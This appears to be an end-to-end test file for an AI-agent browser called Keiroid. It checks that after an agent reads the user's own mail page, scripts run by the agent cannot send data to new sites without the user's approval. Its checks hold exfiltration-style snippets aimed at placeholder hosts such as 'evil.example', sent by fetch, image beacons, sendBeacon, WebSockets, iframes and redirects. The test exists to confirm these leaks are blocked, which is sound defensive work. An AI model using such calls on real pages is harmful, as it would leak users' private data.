// What an agent's script may reach after the agent read the user's own page, agent tabs without pictures, and idle agent tabs
// that stand still. Starts Keiroid from the project on throwaway folders, with local pages only: npm run e2e:scripts
import assert from 'node:assert/strict';
import http from 'node:http';
import path from 'node:path';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import { launch, root, wait } from '../scripts/demo/drive.mjs';
import { escapeHtml } from '../src/main/pages.js';

/** What reached the server: "host/path". @type {string[]} */
const reached = [];
const PIXEL = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');
const site = http.createServer((req, res) => {
  reached.push(`${req.headers.host?.split(':')[0]}${req.url}`);
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.url?.startsWith('/pic')) return res.writeHead(200, { 'Content-Type': 'image/gif' }).end(PIXEL);
  res.setHeader('Content-Type', 'text/html');
  const name = escapeHtml(req.url?.slice(1) ?? '');
  res.end(`<title>${name}</title><h1>Page</h1><img src="/pic${name}" alt="A cat"><p id="n">0</p><script>setInterval(() => { n.textContent = Number(n.textContent) + 1; }, 100)</script>`);
});
site.on('upgrade', (req, socket) => { reached.push(`ws ${req.headers.host?.split(':')[0]}`); socket.destroy(); });
await new Promise((resolve) => site.listen(0, '127.0.0.1', () => resolve(undefined)));
const port = /** @type {import('node:net').AddressInfo} */ (site.address()).port;
const at = (/** @type {string} */ name, host = 'shop.example') => `http://${host}:${port}/${name}`;

// Longer than an agent tab stays drawn after its last use.
process.env.KEIRO_FREEZE_MS = '12000';
const app = await launch({ shields: false, httpsUpgrade: false, systemNotifications: 'off', agentControl: 'full', closeAgentTabs: false }, ['--host-resolver-rules=MAP *.example 127.0.0.1']);
const client = new Client({ name: 'scripts-e2e', version: '1.0.0' });
const invoke = (/** @type {string} */ channel, /** @type {any[]} */ ...args) => app.ui.evaluate(`keiroid.invoke(${[channel, ...args].map((a) => JSON.stringify(a)).join(', ')})`);
const pending = async () => /** @type {any[]} */ (await app.ui.evaluate('__state.agents.pending'));
let failed = 0;
const check = async (/** @type {string} */ name, /** @type {() => Promise<void>} */ fn) => {
  try { await fn(); console.log('PASS', name); } catch (e) {
    failed++; console.log('FAIL', name, '\n', /** @type {Error} */ (e).message.slice(0, 600));
    for (const p of await pending()) await invoke('agents:answer', p.id, false);
  }
};
const until = async (/** @type {() => Promise<any>} */ fn, /** @type {string} */ what, ms = 8000) => {
  for (const end = Date.now() + ms; Date.now() < end; await wait(150)) { const v = await fn().catch(() => null); if (v) return v; }
  throw new Error(`never: ${what}`);
};
const call = async (/** @type {string} */ name, args = {}) => {
  const r = /** @type {any} */ (await client.callTool({ name, arguments: args }));
  return { error: Boolean(r.isError), text: r.content.map((/** @type {{ text?: string }} */ c) => c.text ?? '').join('\n') };
};
const open = async (/** @type {string} */ url) => Number(/^Tab (\d+)/m.exec((await call('open', { url })).text)?.[1]);
const run = (/** @type {number} */ tab, /** @type {string} */ code) => call('run_js', { tab, code });
/** The open question about a site. @param {string} about */
const question = (about) => until(async () => (await pending()).find((p) => p.action.includes(about)), `a question about ${about}`);
const send = (/** @type {string} */ url) => `return fetch(${JSON.stringify(url)}).then(() => 'sent', () => 'blocked')`;

try {
  await app.ui.evaluate(`window.__state = null; keiroid.on('state', (s) => { window.__state = s; }); 0`);
  await client.connect(new StdioClientTransport({ command: process.execPath, args: [path.join(root, 'bin', 'keiroid-mcp.js')], env: app.env }));
  await invoke('nav:go', at('mine', 'mail.example'));
  await until(async () => (await app.targets()).some((/** @type {any} */ t) => t.url === at('mine', 'mail.example')), 'the user’s page');
  let tab = await open(at('work'));

  await check('before it reads anything of the user’s, a script may reach any site', async () => {
    assert.match((await run(tab, send(at('a', 'free.example')))).text, /sent/);
  });
  const mine = Number(/^(\d+)[^\n]*mail\.example/m.exec((await call('tabs')).text)?.[1]);
  await call('read', { tab: mine });
  await check('after that, a new site waits for the user, and no means nothing gets out', async () => {
    const sending = run(tab, send(at('leak', 'evil.example')));
    const asked = await question('evil.example');
    assert.match(asked.action, /evil\.example.*mail\.example/);
    assert.ok(!reached.some((r) => r.startsWith('evil')), 'it got out before the answer');
    await invoke('agents:answer', asked.id, false);
    assert.match((await sending).text, /blocked/);
    assert.ok(!reached.some((r) => r.startsWith('evil')));
  });
  await check('after a no, no other way out works either, now or later', async () => {
    const ways = {
      picture: `new Image().src = ${JSON.stringify(at('x', 'evil1.example'))}`,
      beacon: `navigator.sendBeacon(${JSON.stringify(at('x', 'evil2.example'))}, 'x')`,
      socket: `new WebSocket(${JSON.stringify(at('x', 'evil3.example').replace('http', 'ws'))})`,
      frame: `document.body.append(Object.assign(document.createElement('iframe'), { src: ${JSON.stringify(at('x', 'evil4.example'))} }))`,
      later: `setTimeout(fetch, 1500, '${at('x', 'evil5.example')}')`,
      window: `window.open(${JSON.stringify(at('x', 'evil6.example'))})`,
      page: `setTimeout(location.assign.bind(location), 1700, '${at('x', 'evil7.example')}')`,
    };
    for (const code of Object.values(ways)) await run(tab, `${code}; return 1`);
    await wait(3000);
    assert.deepEqual(reached.filter((r) => r.includes('evil')), []);
    assert.equal((await pending()).length, 0, 'asked again after a no');
  });
  await check('its own site and sites it was on still work, and a yes lets it through', async () => {
    tab = await open(at('again'));
    assert.match((await run(tab, send(at('own')))).text, /sent/);
    const sending = run(tab, send(at('ok', 'fine.example')));
    await invoke('agents:answer', (await question('fine.example')).id, true);
    assert.match((await sending).text, /sent/);
    assert.match((await run(tab, send(at('ok2', 'fine.example')))).text, /sent/, 'asked twice');
  });
  await check('a script on the user’s own page is held the same way', async () => {
    const sending = run(mine, send(at('leak', 'evil8.example')));
    await invoke('agents:answer', (await question('evil8.example')).id, false);
    assert.match((await sending).text, /blocked/);
    // The user going somewhere new in that tab is not the script.
    await invoke('nav:go', at('trip', 'new.example'));
    await until(async () => reached.includes('new.example/trip'), 'the user’s own way');
    assert.equal((await pending()).length, 0);
  });
  await check('agent tabs without pictures, the user’s tabs with them', async () => {
    await invoke('settings:set', { agentPictures: false });
    await wait(300);
    assert.match((await call('read', { tab: await open(at('bare')) })).text, /Page/);
    assert.ok(!reached.includes('shop.example/picbare'), 'the picture loaded');
    await invoke('nav:go', at('full', 'mail.example'));
    await until(async () => reached.includes('mail.example/picfull'), 'the user’s picture');
    await invoke('settings:set', { agentPictures: true });
  });
  await check('an agent tab nobody uses stands still, and goes on with the next call', async () => {
    const idle = await open(at('ticks'));
    const target = await app.connect((/** @type {any} */ t) => t.url === at('ticks'), 5000);
    const count = async () => Number(await Promise.race([target.evaluate('n.textContent'), wait(1500).then(() => -1)]));
    assert.ok(await count() >= 0);
    let last = -2;
    await until(async () => { const now = await count(); await wait(1200); const same = now === last || now === -1; last = now; return same; }, 'it stands still', 60_000);
    const before = Number((await run(idle, 'n.textContent')).text.replace(/\D/g, ''));
    await wait(800);
    assert.ok(Number((await run(idle, 'n.textContent')).text.replace(/\D/g, '')) > before, 'it did not go on');
  });
} finally {
  await client.close().catch(() => {});
  await app.stop();
  site.close();
}
process.exit(failed ? 1 : 0);
